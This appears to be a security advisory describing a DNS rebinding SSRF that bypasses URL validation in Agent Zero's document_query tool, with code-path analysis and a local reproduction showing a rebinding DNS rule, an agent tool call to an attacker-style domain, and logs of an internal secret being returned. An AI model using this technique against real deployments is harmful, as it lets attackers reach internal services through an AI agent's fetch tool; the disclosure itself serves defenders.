# Agent Zero document_query DNS Rebinding SSRF (CVE-2026-4308 fix bypass)

## Vulnerability Introduction

When `document_query` fetches an http(s) document, Agent Zero's `validate_public_http_url()` resolves the hostname and requires every resolved IP to be public, then `requests.Session.get()` resolves the same hostname again to connect; the two resolutions are not pinned to the same IP. An attacker-controlled TTL=0 domain can return a public IP on the first lookup and an internal private IP on the second, bypassing the check and reaching internal services (DNS rebinding TOCTOU). This is a residual issue of the CVE-2026-4308 fix.

**CWE:** CWE-918, CWE-367 · **CVSS 3.1:** 6.8 (`CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:C/C:H/I:N/A:N`, default no-login deployment) · **Affected version:** agent0ai/agent-zero @ a6e41ca5330a (main, 2026-11-20) · **Repository:** https://github.com/agent0ai/agent-zero

**Preconditions:** default deployment with no `AUTH_LOGIN` configured; the attacker can induce the agent to call `document_query`; the attacker controls a TTL=0 domain that can switch between a public IP and an internal IP between the two resolutions; an internal target exists; the target response mimetype must not be `application/octet-stream`.

## vulnerability analysis

**1. Entry point:** `plugins/_document_query/tools/document_query.py:13-64` calls `DocumentQueryHelper.document_get_content(uri)` → `plugins/_document_query/helpers/fetch.py:124-149` `_fetch_http()` calls `fetch_public_http_resource(uri, ...)`.

![plugins/_document_query/helpers/fetch.py 124-149 — _fetch_http calls fetch_public_http_resource](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-19-az-f11-dq-fetch.png)

**2. First resolution (validation):** `helpers/network.py:45-73` `resolve_host_ips()` resolves the hostname via `socket.getaddrinfo`; `helpers/network.py:75-96` `validate_public_http_url()` requires every resolved IP to satisfy `ip.is_global` (line 90).

![helpers/network.py 45-56 — resolve_host_ips: socket.getaddrinfo](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-19-az-f11-resolve.png)

![helpers/network.py 75-94 — validate_public_http_url: all IPs must be is_global](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-19-az-f11-validate.png)

**3. Second resolution (connection):** `helpers/network.py:99-115` `fetch_public_http_resource()` calls `validate_public_http_url(current_url)`, then immediately executes `session.get(current_url, ...)`; `requests`/`urllib3` resolves the hostname again when establishing the connection, so the second DNS answer can return an internal IP. Every redirect hop has the same race window.

![helpers/network.py 99-117 — validate_public_http_url(current_url) then session.get(current_url) resolves again](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-19-az-f11-fetch.png)

**4. Validation and connection are not pinned:** the validation only checks the IPs from the first resolution and does not pin the result to the subsequent connection, so a DNS answer change between the two resolutions bypasses the check.

## Vulnerability reproduction

### data packet (local Agent Zero document_query; direct localhost blocked)

```text
Environment: local Windows Agent Zero (http://127.0.0.1:5000)
Target URL: http://poc1797743663.rebind.test:18080/secret
Local DNS: 127.0.0.1:53 (WLAN DNS temporarily 127.0.0.1; non-rebind domains forwarded)
Rule: *.rebind.test   A query #1 -> 93.184.216.34 (public)
                      A query #2+ -> 127.0.0.1 (internal)
Internal target: http://127.0.0.1:18080/secret -> text/plain F11_INTERNAL_SECRET_OK
Control: direct http://127.0.0.1:18080/secret
```

```text
[Control] Agent Zero validate_public_http_url('http://127.0.0.1:18080/secret')
  -> UnsafeUrlError: Blocked non-public address resolution for '127.0.0.1': 127.0.0.1

[Local DNS log]
13:14:35 A poc1797743663.rebind.test #1 -> 93.184.216.34 from 127.0.0.1
13:14:35 A poc1797743663.rebind.test #2 -> 127.0.0.1 from 127.0.0.1

[Local Agent Zero chat log (ctxf11)]
agent: {"thoughts": ["testing"], "headline": "testing", "tool_name": "document_query", "tool_args": {"document": "http://poc1797743663.rebind.test:18080/secret"}}
document_query | Reading: secret | F11_INTERNAL_SECRET_OK
```

![local DNS rebinding SSRF proof — direct 127.0.0.1 URL blocked; DNS #1 93.184.216.34 -> #2 127.0.0.1; local Agent Zero document_query returned internal secret](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-20-az-f11-local-ssrf.png)
